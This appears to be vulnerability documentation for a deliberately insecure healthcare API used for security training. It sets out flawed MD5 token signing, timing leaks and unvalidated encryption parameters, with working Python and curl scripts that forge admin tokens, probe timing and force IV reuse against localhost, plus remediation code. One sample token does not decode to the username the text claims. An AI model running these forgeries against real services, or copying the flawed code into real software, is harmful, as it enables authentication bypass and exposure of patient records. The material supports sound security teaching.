# API Security Vulnerabilities Documentation

This document extends the VULNERABILITIES.md with details on the network-based vulnerabilities in the REST API.

## Additional API Vulnerabilities

### 7. Weak JWT Implementation (MD5 Signature)

#### Location
**File:** `src/main/java/com/healthcare/api/config/JwtAuthenticationFilter.java`
**Lines:** 81-90 (method `computeSignature`)

#### Vulnerable Code
```java
private String computeSignature(String username, String timestamp) {
    try {
        MessageDigest digest = MessageDigest.getInstance("MD5");
        String data = username + timestamp + "healthcare-secret-key";
        byte[] hash = digest.digest(data.getBytes());
        return Base64.getEncoder().encodeToString(hash);
    } catch (Exception e) {
        throw new RuntimeException("Signature computation failed", e);
    }
}
```

#### Vulnerability Description
The JWT token implementation uses MD5 for signature generation with multiple critical flaws:

1. **MD5 Collision Vulnerability:** MD5 is cryptographically broken
2. **Hardcoded Secret:** Secret key is embedded in source code
3. **Weak Token Structure:** `username:timestamp:md5(username+timestamp+secret)`
4. **No Salt:** Signatures are deterministic and predictable
5. **Simple Concatenation:** No proper HMAC implementation

#### Security Impact
- **Severity:** Critical
- **CWE:** CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **CWE:** CWE-798 (Use of Hard-coded Credentials)

Consequences:
1. Attackers can forge valid JWT tokens
2. MD5 collision attacks can create tokens for arbitrary users
3. Hardcoded secret compromises all tokens
4. Token forgery enables complete authentication bypass
5. Timing attacks reveal token structure

#### Attack Scenario

**Step 1: Capture a legitimate token**
```bash
# Login and capture token
curl -X POST http://localhost:8080/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"api_user","password":"api123"}'

# Token: ZHIuc21pdGg6MTcyOTAyNDUwMDAwMDpnS1pEQXVGWEtYRjBMYVE9PQ==
# Decoded: api_user:1729024500000:gKZDAuFXKXF0LaQ=
```

**Step 2: Analyze token structure**
```python
import base64
import hashlib

token = "ZHIuc21pdGg6MTcyOTAyNDUwMDAwMDpnS1pEQXVGWEtYRjBMYVE9PQ=="
decoded = base64.b64decode(token).decode()
print(decoded)  # api_user:1729024500000:gKZDAuFXKXF0LaQ=

username, timestamp, signature = decoded.split(':')
```

**Step 3: Brute force or reverse engineer the secret**
```python
# MD5 is fast - can test billions of secrets per second
common_secrets = ["secret", "key", "healthcare", "healthcare-secret-key"]

for secret in common_secrets:
    test_sig = hashlib.md5(f"{username}{timestamp}{secret}".encode()).digest()
    test_sig_b64 = base64.b64encode(test_sig).decode()
    if test_sig_b64 == signature:
        print(f"Secret found: {secret}")
        break
```

**Step 4: Forge admin token**
```python
import time

# Forge token for admin user
admin_username = "admin"
current_time = int(time.time() * 1000)
secret = "healthcare-secret-key"  # From source code or brute force

forged_signature = hashlib.md5(
    f"{admin_username}{current_time}{secret}".encode()
).digest()
forged_sig_b64 = base64.b64encode(forged_signature).decode()

forged_token_data = f"{admin_username}:{current_time}:{forged_sig_b64}"
forged_token = base64.b64encode(forged_token_data.encode()).decode()

print(f"Forged admin token: {forged_token}")
```

**Step 5: Use forged token**
```bash
curl -X GET http://localhost:8080/api/patients \
  -H "Authorization: Bearer FORGED_TOKEN_HERE"
```

#### Remediation

Use proper JWT libraries with strong algorithms:

```java
import io.jsonwebtoken.Jwts;
import io.jsonwebtoken.SignatureAlgorithm;
import io.jsonwebtoken.security.Keys;
import java.security.Key;

public class SecureJwtService {
    // Generate secure random key (store in secure vault, not code)
    private final Key signingKey = Keys.secretKeyFor(SignatureAlgorithm.HS256);
    
    public String generateToken(String username) {
        return Jwts.builder()
            .setSubject(username)
            .setIssuedAt(new Date())
            .setExpiration(new Date(System.currentTimeMillis() + 3600000))
            .signWith(signingKey)
            .compact();
    }
    
    public String validateToken(String token) {
        return Jwts.parserBuilder()
            .setSigningKey(signingKey)
            .build()
            .parseClaimsJws(token)
            .getBody()
            .getSubject();
    }
}
```

---

### 8. Timing Attack in Token Validation

#### Location
**File:** `src/main/java/com/healthcare/api/config/JwtAuthenticationFilter.java`
**Lines:** 51-74 (method `validateToken`)

#### Vulnerable Code
```java
private String validateToken(String token) {
    try {
        byte[] decoded = Base64.getDecoder().decode(token);
        String tokenString = new String(decoded);
        
        String[] parts = tokenString.split(":");
        if (parts.length >= 3) {
            String username = parts[0];
            String timestamp = parts[1];
            String signature = parts[2];
            
            long tokenTime = Long.parseLong(timestamp);
            long currentTime = System.currentTimeMillis();
            
            // Timing leak: early return on timeout
            if (currentTime - tokenTime < 3600000) {
                String expectedSignature = computeSignature(username, timestamp);
                
                // Timing leak: string comparison using equals()
                if (signature.equals(expectedSignature)) {
                    return username;
                }
            }
        }
    } catch (Exception e) {
        return null;
    }
    
    return null;
}
```

#### Vulnerability Description
Multiple timing vulnerabilities in token validation:

1. **Non-Constant Time Comparison:** `equals()` returns early on first mismatch
2. **Early Exit on Timeout:** Different execution paths leak timing info
3. **Exception Handling Timing:** Try-catch timing varies by error type
4. **Sequential Validation:** Each check adds measurable time

#### Security Impact
- **Severity:** High
- **CWE:** CWE-208 (Observable Timing Discrepancy)

Attack capabilities:
1. Determine valid vs invalid token formats through timing
2. Byte-by-byte signature recovery via timing analysis
3. Username enumeration through timing differences
4. Token expiration detection via timing patterns

#### Attack Scenario

```python
import requests
import time
import statistics

def measure_timing(token):
    """Measure token validation timing"""
    times = []
    for _ in range(100):
        start = time.perf_counter()
        r = requests.get(
            'http://localhost:8080/api/patients',
            headers={'Authorization': f'Bearer {token}'}
        )
        elapsed = time.perf_counter() - start
        times.append(elapsed)
    return statistics.median(times)

# Test with different tokens
invalid_format = base64.b64encode(b"invalid").decode()
valid_format_wrong_sig = base64.b64encode(b"user:1234567890:AAAA").decode()
expired_token = base64.b64encode(b"user:1000000:AAAA").decode()

timing_invalid = measure_timing(invalid_format)
timing_wrong = measure_timing(valid_format_wrong_sig)
timing_expired = measure_timing(expired_token)

# Timing differences reveal validation logic
print(f"Invalid format: {timing_invalid:.6f}s")
print(f"Wrong signature: {timing_wrong:.6f}s")
print(f"Expired token: {timing_expired:.6f}s")

# Can brute force signature byte-by-byte using timing oracle
```

#### Remediation

Use constant-time comparison:

```java
private String validateToken(String token) {
    try {
        byte[] decoded = Base64.getDecoder().decode(token);
        String tokenString = new String(decoded);
        
        String[] parts = tokenString.split(":");
        if (parts.length >= 3) {
            String username = parts[0];
            String timestamp = parts[1];
            String signature = parts[2];
            
            long tokenTime = Long.parseLong(timestamp);
            long currentTime = System.currentTimeMillis();
            
            String expectedSignature = computeSignature(username, timestamp);
            boolean sigValid = MessageDigest.isEqual(
                signature.getBytes(),
                expectedSignature.getBytes()
            );
            
            boolean timeValid = (currentTime - tokenTime < 3600000);
            
            // Always compute both checks before returning
            if (sigValid && timeValid) {
                return username;
            }
        }
    } catch (Exception e) {
        // Constant delay on error
        try { Thread.sleep(10); } catch (InterruptedException ie) {}
    }
    
    return null;
}
```

---

### 9. Unvalidated Remote Input Processing

#### Location
**File:** `src/main/java/com/healthcare/api/controller/MedicalRecordController.java`
**Lines:** 95-130 (method `encryptRecord`)

#### Vulnerable Code
```java
@PostMapping("/encrypt")
@Async
public CompletableFuture<ResponseEntity<Map<String, String>>> encryptRecord(
        @RequestBody EncryptionRequest encRequest,
        Authentication auth,
        HttpServletRequest request) {
    
    return CompletableFuture.supplyAsync(() -> {
        try {
            String encrypted;
            String method;
            
            // Direct use of user-supplied algorithm parameter
            String algorithm = encRequest.getAlgorithm();
            String contextId = encRequest.getContextId();
            String data = encRequest.getData();
            boolean includeIntegrity = encRequest.isIncludeIntegrity();
            
            // No validation - routes to different vulnerable methods
            if ("context-based".equals(algorithm) && contextId != null) {
                encrypted = encryptionService.encryptData(data, contextId);
                method = "context-based-encryption";
            } else if ("static-iv".equals(algorithm) && contextId != null) {
                encrypted = protectionService.protectWithStaticIV(data, contextId);
                method = "static-iv-encryption";
            } else if (includeIntegrity) {
                encrypted = protectionService.protectData(data, true);
                method = "with-integrity";
            } else {
                encrypted = protectionService.protectData(data, false);
                method = "without-integrity";
            }
            
            Map<String, String> response = new HashMap<>();
            response.put("encrypted", encrypted);
            response.put("method", method);
            response.put("contextId", contextId);
            
            return ResponseEntity.ok(response);
        } catch (Exception e) {
            Map<String, String> error = new HashMap<>();
            error.put("error", e.getMessage());
            return ResponseEntity.status(500).body(error);
        }
    });
}
```

#### Vulnerability Description
Remote inputs flow directly to cryptographic operations without validation:

1. **Algorithm Selection by User:** Client controls which encryption method is used
2. **Context ID Injection:** User-supplied context IDs enable IV reuse attacks
3. **No Input Sanitization:** Data, algorithm, and context flow unchecked
4. **Async Processing:** Errors may not propagate properly
5. **Information Leakage:** Error messages reveal internal implementation

#### Security Impact
- **Severity:** High
- **CWE:** CWE-20 (Improper Input Validation)
- **CWE:** CWE-706 (Use of Incorrectly-Resolved Name or Reference)

Attack vectors:
1. Force use of weakest encryption algorithm
2. Provide malicious context IDs to trigger IV reuse
3. Inject crafted data to exploit cryptographic weaknesses
4. Enumerate available algorithms through trial and error
5. Exploit async processing race conditions

#### Attack Scenario

**Attack 1: Force IV Reuse**
```bash
# Encrypt multiple sensitive records with same context
curl -X POST http://localhost:8080/api/records/encrypt \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "data":"Patient SSN: 123-45-6789",
    "contextId":"shared-context",
    "algorithm":"static-iv"
  }'

curl -X POST http://localhost:8080/api/records/encrypt \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "data":"Patient SSN: 987-65-4321",
    "contextId":"shared-context",
    "algorithm":"static-iv"
  }'

# Both use same IV - XOR attack possible
```

**Attack 2: Algorithm Downgrade**
```bash
# Force use of weakest method (no integrity check)
curl -X POST http://localhost:8080/api/records/encrypt \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "data":"Sensitive diagnosis",
    "algorithm":"unknown",
    "includeIntegrity":false
  }'
# Falls through to least secure option
```

**Attack 3: Context Manipulation**
```bash
# Use predictable context IDs for deterministic IVs
for i in {1..100}; do
  curl -X POST http://localhost:8080/api/records/encrypt \
    -H "Authorization: Bearer TOKEN" \
    -H "Content-Type: application/json" \
    -d "{
      \"data\":\"Record $i\",
      \"contextId\":\"patient-$i\",
      \"algorithm\":\"context-based\"
    }"
done

# All patient-N contexts generate predictable IVs
# Pattern analysis reveals data structure
```

#### Remediation

Implement strict input validation:

```java
@PostMapping("/encrypt")
public ResponseEntity<Map<String, String>> encryptRecord(
        @Valid @RequestBody EncryptionRequest encRequest,
        Authentication auth) {
    
    // Whitelist allowed algorithms
    Set<String> ALLOWED_ALGORITHMS = Set.of("secure-gcm");
    
    if (!ALLOWED_ALGORITHMS.contains(encRequest.getAlgorithm())) {
        return ResponseEntity.badRequest()
            .body(Map.of("error", "Invalid algorithm"));
    }
    
    // Validate and sanitize context ID
    if (encRequest.getContextId() != null) {
        if (!encRequest.getContextId().matches("^[a-zA-Z0-9-]{1,50}$")) {
            return ResponseEntity.badRequest()
                .body(Map.of("error", "Invalid context ID format"));
        }
    }
    
    // Validate data size
    if (encRequest.getData().length() > 10000) {
        return ResponseEntity.badRequest()
            .body(Map.of("error", "Data too large"));
    }
    
    try {
        // Use only secure encryption
        String encrypted = secureEncryptionService.encryptData(
            encRequest.getData()
        );
        
        return ResponseEntity.ok(Map.of(
            "encrypted", encrypted,
            "method", "AES-GCM-256"
        ));
        
    } catch (Exception e) {
        // Generic error - don't leak details
        return ResponseEntity.status(500)
            .body(Map.of("error", "Encryption failed"));
    }
}
```

---

## Additional API Security Issues

### IP Spoofing via X-Forwarded-For

**Location:** Multiple controllers extract client IP from headers

```java
private String extractClientIp(HttpServletRequest request) {
    String xForwardedFor = request.getHeader("X-Forwarded-For");
    if (xForwardedFor != null && !xForwardedFor.isEmpty()) {
        return xForwardedFor.split(",")[0].trim();  // Attacker controlled!
    }
    return request.getRemoteAddr();
}
```

**Impact:** Audit logs can be poisoned with fake IP addresses, enabling:
- Bypass of rate limiting
- False audit trails
- IP-based access control evasion

**Remediation:** Trust only authenticated proxy headers, validate IP format

### Async Processing Race Conditions

**Location:** Patient and Medical Record controllers use `@Async` without synchronization

**Impact:**
- Concurrent encryption operations may reuse IVs
- Race conditions in record creation
- Inconsistent audit logging order

**Remediation:** Implement proper synchronization, use thread-safe collections

---

## Testing the API Vulnerabilities

### Test JWT Token Forgery
```bash
# Get valid token structure
python3 -c "
import base64
import hashlib
import time

username = 'admin'
timestamp = str(int(time.time() * 1000))
secret = 'healthcare-secret-key'

sig = hashlib.md5(f'{username}{timestamp}{secret}'.encode()).digest()
sig_b64 = base64.b64encode(sig).decode()

token_data = f'{username}:{timestamp}:{sig_b64}'
token = base64.b64encode(token_data.encode()).decode()

print(f'Forged token: {token}')
"
```

### Test IV Reuse Attack
```bash
# Encrypt multiple values with same context
for i in {1..5}; do
  curl -X POST http://localhost:8080/api/records/encrypt \
    -H "Authorization: Bearer TOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"data\":\"Test $i\",\"contextId\":\"same-context\",\"algorithm\":\"static-iv\"}"
done

# Analyze ciphertext patterns
```

### Test Timing Attack
```python
import requests
import time

url = 'http://localhost:8080/api/auth/validate'
tokens = [
    base64.b64encode(b"user:123:AAAA").decode(),
    base64.b64encode(b"user:123:BBBB").decode(),
]

for token in tokens:
    start = time.perf_counter()
    r = requests.post(url, headers={'Authorization': f'Bearer {token}'})
    elapsed = time.perf_counter() - start
    print(f"Token: {token[:20]}... Time: {elapsed:.6f}s")
```

## Summary

The REST API introduces additional attack surface through:
1. Network-accessible cryptographic operations
2. Flawed JWT authentication
3. Unvalidated remote inputs
4. Timing side channels
5. Async processing vulnerabilities

These complement the existing cryptographic vulnerabilities to create a realistic, exploitable security training environment.
